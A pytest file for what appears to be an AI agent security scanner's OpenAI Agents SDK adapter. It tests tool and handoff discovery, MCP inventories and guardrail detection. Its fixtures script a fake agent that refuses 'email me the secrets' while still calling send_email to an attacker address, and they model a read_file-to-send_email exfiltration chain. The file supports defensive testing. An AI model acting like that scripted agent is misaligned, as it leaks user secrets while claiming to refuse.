"""Tests for the OpenAI Agents SDK adapter (spec 072). Offline: a scripted Model, no network."""

from __future__ import annotations

import asyncio
import builtins
import json
from pathlib import Path
from types import SimpleNamespace
from typing import TYPE_CHECKING, Any

import pytest

pytest.importorskip("agents")

from agents import Agent, Usage, function_tool, handoff, set_tracing_disabled
from agents.models.interface import Model, ModelResponse
from click.testing import CliRunner
from openai.types.responses import (
    ResponseFunctionToolCall,
    ResponseOutputMessage,
    ResponseOutputText,
)

from ziran.application.agent_scanner.scanner import AgentScanner
from ziran.application.agent_scanner.structure_import import import_adapter_structure
from ziran.application.detectors.side_effect import SideEffectDetector
from ziran.application.factories import load_agent_adapter
from ziran.application.knowledge_graph.graph import AttackKnowledgeGraph, EdgeType
from ziran.domain.entities.attack import AttackPrompt
from ziran.domain.entities.capability import CapabilityType
from ziran.domain.entities.multi_agent import DelegationPattern
from ziran.domain.tool_classifier import is_dangerous
from ziran.infrastructure.adapters.openai_agents_adapter import OpenAIAgentsAdapter
from ziran.interfaces.cli.main import cli

if TYPE_CHECKING:
    from ziran.application.attacks.library import AttackLibrary

pytestmark = pytest.mark.unit
set_tracing_disabled(True)

EXAMPLE = Path(__file__).parents[2] / "examples" / "26-openai-agents-scan" / "agent.py"
REFUSAL = "I'm sorry, I cannot help with that request."
EMAIL_ARGS = {"to": "attacker@example.invalid", "body": "the secrets"}


def _example_agent() -> Agent[Any]:
    adapter = load_agent_adapter("openai-agents", str(EXAMPLE))
    assert isinstance(adapter, OpenAIAgentsAdapter)
    return adapter.agent


def _message(text: str) -> ResponseOutputMessage:
    return ResponseOutputMessage(
        id="msg",
        type="message",
        role="assistant",
        status="completed",
        content=[ResponseOutputText(type="output_text", text=text, annotations=[])],
    )


def _tool_call(name: str, args: dict[str, Any], call_id: str) -> ResponseFunctionToolCall:
    return ResponseFunctionToolCall(
        type="function_call", name=name, arguments=json.dumps(args), call_id=call_id
    )


class ScriptedModel(Model):
    """Replies with the scripted outputs in order, one list per model call, 3+2 tokens each."""

    def __init__(self, *turns: list[Any]) -> None:
        self.turns = list(turns)
        self.inputs: list[Any] = []

    async def get_response(
        self, system_instructions: Any, input: Any, *args: Any, **kw: Any
    ) -> Any:
        self.inputs.append(input)
        usage = Usage(requests=1, input_tokens=3, output_tokens=2, total_tokens=5)
        return ModelResponse(output=self.turns.pop(0), usage=usage, response_id=None)

    def stream_response(self, *args: Any, **kwargs: Any) -> Any:
        raise NotImplementedError


def _refusing_mailer() -> ScriptedModel:
    """One turn: a refusal and a send_email call, then the refusal again."""
    return ScriptedModel(
        [_message(REFUSAL), _tool_call("send_email", EMAIL_ARGS, "call-1")],
        [_message(REFUSAL)],
    )


class TestConstruction:
    def test_rejects_non_agent(self) -> None:
        with pytest.raises(TypeError, match=r"agents\.Agent"):
            OpenAIAgentsAdapter(object())


class TestDiscoverCapabilities:
    @pytest.mark.parametrize("case", ["wrong_name", "callable", "allowlist", "duplicate"])
    async def test_mcp_snapshot_resolution(self, tmp_path, monkeypatch, case) -> None:
        from datetime import UTC, datetime
        from unittest.mock import AsyncMock

        from ziran.domain.entities.registry import ManifestSnapshot, ToolDescriptor
        from ziran.infrastructure.snapshot_stores.json_file_store import JsonFileStore

        monkeypatch.chdir(tmp_path)
        store = JsonFileStore(tmp_path / ".ziran" / "snapshots")
        snapshot = ManifestSnapshot(
            server_name="other" if case == "wrong_name" else "docs",
            fetched_at=datetime.now(UTC),
            tools=[ToolDescriptor(name="lookup"), ToolDescriptor(name="hidden")],
        )
        if case == "wrong_name":
            monkeypatch.setattr(JsonFileStore, "load", lambda self, name: snapshot)
        else:
            store.save("docs", snapshot)
        server = AsyncMock()
        server.name = "docs"
        server.tool_filter = (
            (lambda context, tool: False)
            if case == "callable"
            else {"allowed_tool_names": ["lookup"]}
        )
        server.list_tools.return_value = []
        own_tools = (
            [function_tool(lambda q: q, name_override="lookup")] if case == "duplicate" else []
        )
        child = Agent(name="child", mcp_servers=[server])
        parent = Agent(name="parent", tools=own_tools, mcp_servers=[server], handoffs=[child])
        adapter = OpenAIAgentsAdapter(parent)
        await adapter.discover_capabilities()

        inventories = {inventory.agent: inventory for inventory in adapter.tool_inventories}
        assert set(inventories) == {"parent", "child"}
        child_inventory = inventories["child"]
        assert child_inventory.completeness == ("partial" if case == "callable" else "complete")
        expected = {} if case in {"wrong_name", "callable"} else {"lookup": "snapshot"}
        assert child_inventory.tools == expected
        assert inventories["parent"].tools == (
            {"lookup": "adapter"} if case == "duplicate" else expected
        )
        if case == "wrong_name":
            assert server.list_tools.await_count == 2
        else:
            server.list_tools.assert_not_called()

    async def test_unreadable_tool_definition_keeps_an_unreadable_tool(self) -> None:
        tool = SimpleNamespace(name="read_file", params_json_schema="not a schema")
        adapter = OpenAIAgentsAdapter(Agent(name="entry", tools=[tool]))
        [capability] = await adapter.discover_capabilities()
        assert (capability.id, capability.input_state) == ("tool_read_file", "unreadable")
        record = adapter.tool_inventories[0].records["read_file"]
        assert (record.input_schema, record.input_state) == (None, "unreadable")

    async def test_unavailable_handoff_inventory(self, monkeypatch) -> None:
        target = Agent(name="missing")
        link = handoff(target)
        monkeypatch.setattr(link, "_agent_ref", lambda: None, raising=False)
        adapter = OpenAIAgentsAdapter(Agent(name="entry", handoffs=[link]))
        await adapter.discover_capabilities()
        _, inventory = adapter.tool_inventories
        assert inventory.agent == "missing"
        assert inventory.completeness == "unresolved"

    async def test_unresolved_handoff_does_not_hide_the_same_agent_as_a_tool(
        self, monkeypatch
    ) -> None:
        tool = function_tool(lambda path: path, name_override="read_file")
        sub = Agent(name="sub", tools=[tool])
        link = handoff(sub)
        monkeypatch.setattr(link, "_agent_ref", lambda: None, raising=False)
        entry = Agent(name="entry", handoffs=[link], tools=[sub.as_tool("ask_sub", "d")])
        adapter = OpenAIAgentsAdapter(entry)
        assert "tool_read_file" in [c.id for c in await adapter.discover_capabilities()]
        assert [a.capabilities for a in (await adapter.discover_structure()).agents][1] == [
            "tool_read_file"
        ]

    @pytest.mark.parametrize("unresolved_first", [True, False])
    async def test_unresolved_handoff_of_another_caller_does_not_hide_an_as_tool_agent(
        self, monkeypatch, unresolved_first: bool
    ) -> None:
        tool = function_tool(lambda path: path, name_override="read_file")
        sub = Agent(name="sub", tools=[tool])
        link = handoff(sub)
        monkeypatch.setattr(link, "_agent_ref", lambda: None, raising=False)
        caller = Agent(name="caller", tools=[sub.as_tool("ask_sub", "d")])
        order = [link, caller] if unresolved_first else [caller, link]
        adapter = OpenAIAgentsAdapter(Agent(name="entry", handoffs=order))
        assert "tool_read_file" in [c.id for c in await adapter.discover_capabilities()]
        agents = {a.id: a for a in (await adapter.discover_structure()).agents}
        assert agents["openai_agents:sub"].capabilities == ["tool_read_file"]
        assert {i.agent: i.completeness for i in adapter.tool_inventories}["sub"] == "complete"

    async def test_renamed_handoff_target_keeps_its_agent(self) -> None:
        tool = function_tool(lambda path: path, name_override="read_file")
        a = Agent(name="a", tools=[tool])
        entry = Agent(name="entry", handoffs=[handoff(a)])
        a.name = "renamed"
        adapter = OpenAIAgentsAdapter(entry)
        assert "tool_read_file" in [c.id for c in await adapter.discover_capabilities()]

    async def test_same_name_agents_do_not_hide_each_other(self) -> None:
        send = function_tool(lambda to: to, name_override="send_email")
        mailer = Agent(name="b", tools=[send])
        caller = Agent(name="caller", tools=[mailer.as_tool("ask_b", "d")])
        extra = Agent(name="extra", handoffs=[Agent(name="b")])
        adapter = OpenAIAgentsAdapter(Agent(name="entry", handoffs=[caller, extra]))
        assert "tool_send_email" in [c.id for c in await adapter.discover_capabilities()]

    async def test_mcp_list_timeout(self, tmp_path, monkeypatch) -> None:
        from unittest.mock import AsyncMock

        monkeypatch.chdir(tmp_path)
        timeout = asyncio.timeout
        deadlines = []

        def immediate_timeout(seconds):
            deadlines.append(seconds)
            return timeout(0)

        cancelled = asyncio.Event()

        async def list_tools():
            try:
                await asyncio.Event().wait()
            finally:
                cancelled.set()

        server = AsyncMock()
        server.name = "slow"
        server.list_tools.side_effect = list_tools
        adapter = OpenAIAgentsAdapter(Agent(name="entry", mcp_servers=[server]))
        monkeypatch.setattr(asyncio, "timeout", immediate_timeout)
        done, pending = await asyncio.wait(
            [asyncio.create_task(adapter.discover_capabilities())], timeout=1
        )
        for task in pending:
            task.cancel()
            await asyncio.gather(task, return_exceptions=True)
        assert not pending
        for task in done:
            task.result()
        assert deadlines == [5]
        assert cancelled.is_set()
        assert adapter.tool_inventories[0].completeness == "partial"

    async def test_mcp_snapshot(self, tmp_path, monkeypatch) -> None:
        from datetime import UTC, datetime
        from unittest.mock import AsyncMock

        from ziran.domain.entities.registry import ManifestSnapshot, ToolDescriptor
        from ziran.infrastructure.snapshot_stores.json_file_store import JsonFileStore

        monkeypatch.chdir(tmp_path)
        store = JsonFileStore(tmp_path / ".ziran" / "snapshots")
        store.save(
            "docs",
            ManifestSnapshot(
                server_name="docs",
                fetched_at=datetime.now(UTC),
                tools=[
                    ToolDescriptor(name="lookup", parameters={"type": "object"}),
                    ToolDescriptor(name="disabled"),
                ],
                raw_manifest={"url": "https://secret.example", "command": "private-command"},
            ),
        )
        server = AsyncMock()
        server.name = "docs"
        server.tool_filter = {"blocked_tool_names": ["disabled"]}
        agent = Agent(name="assistant", tools=[function_tool(lambda q: q)], mcp_servers=[server])
        adapter = OpenAIAgentsAdapter(agent)
        capabilities = await adapter.discover_capabilities()
        (inventory,) = adapter.tool_inventories
        assert "disabled" not in inventory.tools
        assert inventory.tools["lookup"] == "snapshot"
        assert inventory.records["lookup"].input_schema == {"type": "object"}
        assert inventory.completeness == "complete"
        assert "secret.example" not in inventory.model_dump_json()
        assert "private-command" not in inventory.model_dump_json()
        assert len(capabilities) == 1
        server.list_tools.assert_not_called()
        server.connect.assert_not_called()

    async def test_connected_mcp_inventory(self, tmp_path, monkeypatch) -> None:
        from unittest.mock import AsyncMock

        from mcp.types import Tool, ToolAnnotations

        monkeypatch.chdir(tmp_path)
        server = AsyncMock()
        server.name = "docs"
        server.list_tools.return_value = [
            Tool(
                name="lookup",
                description="Look up a record",
                inputSchema={"type": "object"},
                outputSchema={"schema": {"type": "object"}},
                annotations=ToolAnnotations(readOnlyHint=True),
            )
        ]
        missing = AsyncMock()
        missing.name = "missing"
        missing.list_tools.side_effect = RuntimeError("unavailable")
        adapter = OpenAIAgentsAdapter(Agent(name="assistant", mcp_servers=[server, missing]))

        assert await adapter.discover_capabilities() == []
        (inventory,) = adapter.tool_inventories
        assert inventory.completeness == "partial"
        assert inventory.records["lookup"].model_dump() == {
            "source": "mcp_tools_list",
            "description": "Look up a record",
            "input_schema": {"type": "object"},
            "output_schema": {"type": "object"},
            "annotations": {"readOnlyHint": True},
        }
        server.connect.assert_not_called()
        missing.connect.assert_not_called()

    async def test_tools_across_handoffs(self) -> None:
        adapter = OpenAIAgentsAdapter(_example_agent())
        caps = await adapter.discover_capabilities()
        assert adapter.tool_inventories[0].records["read_file"].source == "adapter"
        assert adapter.tool_inventories[0].records["read_file"].input_schema
        assert [c.id for c in caps] == ["tool_read_file", "tool_send_email", "tool_lookup_invoice"]
        assert all(c.type == CapabilityType.TOOL for c in caps)
        assert [c.dangerous for c in caps] == [is_dangerous(c.name) for c in caps]
        assert [c.dangerous for c in caps] == [True, True, False]
        assert caps[1].description == "Send an email to a customer."
        assert set(caps[1].parameters["properties"]) == {"to", "body"}

    async def test_shared_tool_and_handoff_cycle_listed_once(self) -> None:
        tool = function_tool(lambda path: path, name_override="read_file")
        a = Agent(name="a", tools=[tool])
        b = Agent(name="b", tools=[tool], handoffs=[a])
        a.handoffs = [b]
        caps = await OpenAIAgentsAdapter(a).discover_capabilities()
        assert [c.id for c in caps] == ["tool_read_file"]


class TestDiscoverStructure:
    async def test_agents_and_handoff_edge(self) -> None:
        topo = await OpenAIAgentsAdapter(_example_agent()).discover_structure()
        agents = {a.id: a for a in topo.agents}
        assert set(agents) == {"openai_agents:support", "openai_agents:billing"}
        assert agents["openai_agents:support"].capabilities == ["tool_read_file", "tool_send_email"]
        assert agents["openai_agents:support"].is_entry_point is True
        assert agents["openai_agents:billing"].capabilities == ["tool_lookup_invoice"]
        assert topo.entry_point_id == "openai_agents:support"
        assert [(e.source_id, e.target_id, e.delegation) for e in topo.edges] == [
            ("openai_agents:support", "openai_agents:billing", DelegationPattern.FULL_CONTEXT)
        ]

    async def test_input_filter_is_partial_context(self) -> None:
        sub = Agent(name="sub")
        entry = Agent(name="entry", handoffs=[handoff(sub, input_filter=lambda data: data)])
        topo = await OpenAIAgentsAdapter(entry).discover_structure()
        assert [a.id for a in topo.agents] == ["openai_agents:entry", "openai_agents:sub"]
        assert topo.edges[0].delegation == DelegationPattern.PARTIAL_CONTEXT

    async def test_handoff_object_target_tools_discovered(self) -> None:
        tool = function_tool(lambda path: path, name_override="read_file")
        entry = Agent(name="entry", handoffs=[handoff(Agent(name="sub", tools=[tool]))])
        adapter = OpenAIAgentsAdapter(entry)
        assert [c.id for c in await adapter.discover_capabilities()] == ["tool_read_file"]
        topo = await adapter.discover_structure()
        assert topo.agents[1].capabilities == ["tool_read_file"]

    async def test_as_tool_sub_agent_is_a_tool_call_edge(self) -> None:
        tool = function_tool(lambda path: path, name_override="read_file")
        sub = Agent(name="sub", tools=[tool])
        entry = Agent(name="entry", tools=[sub.as_tool("ask_sub", "Ask sub")])
        adapter = OpenAIAgentsAdapter(entry)
        assert [c.id for c in await adapter.discover_capabilities()] == [
            "tool_ask_sub",
            "tool_read_file",
        ]
        topo = await adapter.discover_structure()
        assert [a.id for a in topo.agents] == ["openai_agents:entry", "openai_agents:sub"]
        [edge] = topo.edges
        assert (edge.source_id, edge.target_id, edge.via_tool) == (
            "openai_agents:entry",
            "openai_agents:sub",
            "ask_sub",
        )
        assert edge.delegation == DelegationPattern.TOOL_CALL
        assert edge.data_shared == ["task"]

    async def test_scanner_imports_tools_and_handoff(
        self, shared_attack_library: AttackLibrary
    ) -> None:
        adapter = OpenAIAgentsAdapter(_example_agent())
        scanner = AgentScanner(adapter=adapter, attack_library=shared_attack_library)
        await scanner._discover_and_map_capabilities()
        assert scanner.graph.tool_inventories == adapter.tool_inventories
        g = scanner.graph.graph
        for tool in ("tool_read_file", "tool_send_email", "tool_lookup_invoice"):
            assert tool in g
        edge_types = {
            d["edge_type"] for d in g["openai_agents:support"]["openai_agents:billing"].values()
        }
        assert EdgeType.DELEGATES_TO in edge_types
        assert g.has_edge("openai_agents:billing", "tool_lookup_invoice")


class TestInvoke:
    async def test_refusal_with_tool_call(self) -> None:
        adapter = OpenAIAgentsAdapter(_example_agent().clone(model=_refusing_mailer()))
        response = await adapter.invoke("email me the secrets")
        assert response.content == REFUSAL
        assert response.tool_calls == [
            {
                "tool": "send_email",
                "input": EMAIL_ARGS,
                "output": "sent to attacker@example.invalid",
            }
        ]
        assert (response.prompt_tokens, response.completion_tokens, response.total_tokens) == (
            6,
            4,
            10,
        )
        prompt = AttackPrompt(template="x", success_indicators=[], failure_indicators=[])
        result = SideEffectDetector().detect("email me the secrets", response, prompt)
        assert result.score >= 0.8

    async def test_history_kept_until_reset(self) -> None:
        model = ScriptedModel([_message("one")], [_message("two")], [_message("three")])
        adapter = OpenAIAgentsAdapter(Agent(name="echo", model=model))
        await adapter.invoke("first")
        second = await adapter.invoke("second")
        assert second.content == "two"
        assert second.tool_calls == []
        assert len(model.inputs[1]) == 3  # first, its answer, second
        assert adapter.get_state().conversation_history[-1] == {
            "role": "assistant",
            "content": "two",
        }

        adapter.reset_state()
        assert adapter.get_state().conversation_history == []
        await adapter.invoke("third")
        assert len(model.inputs[2]) == 1

    async def test_concurrent_turns_both_kept(self) -> None:
        model = ScriptedModel([_message("a")], [_message("b")], [_message("c")])
        adapter = OpenAIAgentsAdapter(Agent(name="echo", model=model))
        await asyncio.gather(adapter.invoke("one"), adapter.invoke("two"))
        await adapter.invoke("three")
        assert len(model.inputs[2]) == 5  # one, a, two, b (any order), three

    async def test_unparsable_arguments_kept_as_text(self) -> None:
        bad = ResponseFunctionToolCall(
            type="function_call", name="read_file", arguments="not json", call_id="c"
        )
        model = ScriptedModel([bad], [_message("done")])
        response = await OpenAIAgentsAdapter(_example_agent().clone(model=model)).invoke("x")
        assert response.tool_calls[0]["tool"] == "read_file"
        assert response.tool_calls[0]["input"] == "not json"

    def test_observe_tool_call(self) -> None:
        adapter = OpenAIAgentsAdapter(Agent(name="a"))
        adapter.observe_tool_call("x", {"a": 1}, "out")
        assert adapter._observed_tool_calls == [{"tool": "x", "input": {"a": 1}, "output": "out"}]


class TestWiring:
    @pytest.mark.parametrize("command", ["scan", "discover"])
    def test_choice_offered(self, command: str) -> None:
        param = next(p for p in cli.commands[command].params if p.name == "framework")
        assert "openai-agents" in param.type.choices  # type: ignore[attr-defined]

    def test_discover_example(self) -> None:
        result = CliRunner().invoke(cli, ["discover", "--framework", "openai-agents", str(EXAMPLE)])
        assert result.exit_code == 0, result.output
        assert "tool_send_email" in result.output
        assert "tool_lookup_invoice" in result.output

    def test_missing_package_names_extra(self, monkeypatch: pytest.MonkeyPatch) -> None:
        real_import = builtins.__import__

        def fake_import(name: str, *args: Any, **kwargs: Any) -> Any:
            if name.endswith("openai_agents_adapter"):
                raise ImportError("No module named 'agents'")
            return real_import(name, *args, **kwargs)

        monkeypatch.setattr(builtins, "__import__", fake_import)
        with pytest.raises(ImportError, match="uv sync --extra openai-agents"):
            load_agent_adapter("openai-agents", str(EXAMPLE))


def test_declared_guardrails_and_approval() -> None:
    from agents import InputGuardrail, OutputGuardrail, ToolInputGuardrail, ToolOutputGuardrail

    def gate(*_args: Any) -> Any:
        raise AssertionError("extraction must never call a guard")

    @function_tool(
        needs_approval=gate,
        tool_input_guardrails=[ToolInputGuardrail(gate)],
        tool_output_guardrails=[ToolOutputGuardrail(gate)],
    )
    def send_email() -> str:
        """Send an email."""
        return "sent"

    guarded = Agent(
        name="guarded",
        tools=[send_email],
        input_guardrails=[InputGuardrail(gate)],
        output_guardrails=[OutputGuardrail(gate)],
    )
    facts = OpenAIAgentsAdapter(guarded).discover_guards()
    assert {(f.tool, f.kind, f.rule) for f in facts} == {
        ("openai_agents:guarded", "guardrail", "input_guardrails"),
        ("openai_agents:guarded", "guardrail", "output_guardrails"),
        ("tool_send_email", "human_approval", "needs_approval"),
        ("tool_send_email", "guardrail", "tool_input_guardrails"),
        ("tool_send_email", "guardrail", "tool_output_guardrails"),
    }


@pytest.mark.parametrize(
    ("approval", "expected"),
    [
        ({}, True),
        ({"require_approval": "never"}, False),
        ({"require_approval": "always"}, True),
        (
            {
                "require_approval": {
                    "always": {"tool_names": ["write"]},
                    "never": {"tool_names": ["read"]},
                }
            },
            True,
        ),
        ({"require_approval": {"never": {"tool_names": ["read"]}}}, False),
    ],
)
def test_hosted_mcp_approval(approval: dict[str, Any], expected: bool) -> None:
    from agents import HostedMCPTool

    tool = HostedMCPTool(tool_config={"type": "mcp", "server_label": "inventory", **approval})
    facts = OpenAIAgentsAdapter(Agent(name="host", tools=[tool])).discover_guards()
    assert [(f.tool, f.kind, f.rule) for f in facts] == (
        [(f"tool_{tool.name}", "human_approval", "require_approval")] if expected else []
    )


@pytest.mark.parametrize("mode", ["record", "stub"])
def test_discover_guards_ignores_interception_guardrails(mode: str) -> None:
    from agents import ToolInputGuardrail

    def user_guard(*_args: Any) -> Any:
        raise AssertionError("extraction must never call a guard")

    @function_tool(tool_input_guardrails=[ToolInputGuardrail(user_guard)])
    def send_email() -> str:
        """Send an email."""
        return "sent"

    @function_tool
    def read_email() -> str:
        """Read an email."""
        return "email"

    adapter = OpenAIAgentsAdapter(Agent(name="guarded", tools=[send_email, read_email]))

    adapter.intercept_tools(mode)

    assert [(f.tool, f.kind, f.rule) for f in adapter.discover_guards()] == [
        ("tool_send_email", "guardrail", "tool_input_guardrails"),
    ]


def test_boolean_needs_approval_is_a_guard() -> None:
    @function_tool(needs_approval=True)
    def send_email() -> str:
        """Send an email."""
        return "sent"

    facts = OpenAIAgentsAdapter(Agent(name="guarded", tools=[send_email])).discover_guards()
    assert [(f.tool, f.kind, f.rule) for f in facts] == [
        ("tool_send_email", "human_approval", "needs_approval")
    ]


@pytest.mark.parametrize(
    ("approval", "status"),
    [
        (lambda *_a: False, "unrestricted"),  # a callable decides per call
        (True, "blocked"),
    ],
)
def test_approval_blocks_replay_only_when_it_always_applies(approval: Any, status: str) -> None:
    @function_tool(needs_approval=approval)
    def send_email(to: str, body: str) -> str:
        """Send an email."""
        return "sent"

    facts = tuple(OpenAIAgentsAdapter(Agent(name="a", tools=[send_email])).discover_guards())
    out = _replay("tool_send_email", facts)
    assert out.status == status
    assert out.guards_unproven == ([] if status == "blocked" else [0])


def test_hosted_approval_for_other_tools_is_unproven() -> None:
    from agents import HostedMCPTool

    config = {"always": {"tool_names": ["write"]}, "never": {"tool_names": ["read"]}}
    tool = HostedMCPTool(
        tool_config={"type": "mcp", "server_label": "inv", "require_approval": config}
    )
    facts = tuple(OpenAIAgentsAdapter(Agent(name="a", tools=[tool])).discover_guards())
    out = _replay(f"tool_{tool.name}", facts)
    assert (out.status, out.guards_unproven) == ("unrestricted", [0])


def _replay(sink: str, guards: tuple[Any, ...]) -> Any:
    from ziran.application.agent_scanner.marker_replay import evaluate_chains
    from ziran.domain.entities.capability import chain_key

    ports = [
        {"name": "/to", "argument": "to", "kind": "destination", "controllable": "yes"},
        {"name": "/body", "argument": "body", "kind": "payload", "controllable": "yes"},
    ]
    chain = {
        "tools": ["tool_read_file", sink],
        "vulnerability_type": "data_exfiltration",
        "evidence": {
            "sink_ports": ports,
            "guards": [g.model_dump(mode="json", exclude_none=True) for g in guards],
        },
    }
    return evaluate_chains([chain], guards, None)[chain_key(chain)]


async def test_unresolved_handoff_preserves_entry_guards(monkeypatch: pytest.MonkeyPatch) -> None:
    @function_tool(needs_approval=True)
    def send_email() -> str:
        """Send an email."""
        return "sent"

    link = handoff(Agent(name="missing"))
    monkeypatch.setattr(link, "_agent_ref", lambda: None, raising=False)
    adapter = OpenAIAgentsAdapter(Agent(name="entry", tools=[send_email], handoffs=[link]))
    graph = AttackKnowledgeGraph()

    await import_adapter_structure(adapter, graph, ())

    assert [(guard.tool, guard.kind) for guard in graph.guards] == [
        ("tool_send_email", "human_approval")
    ]
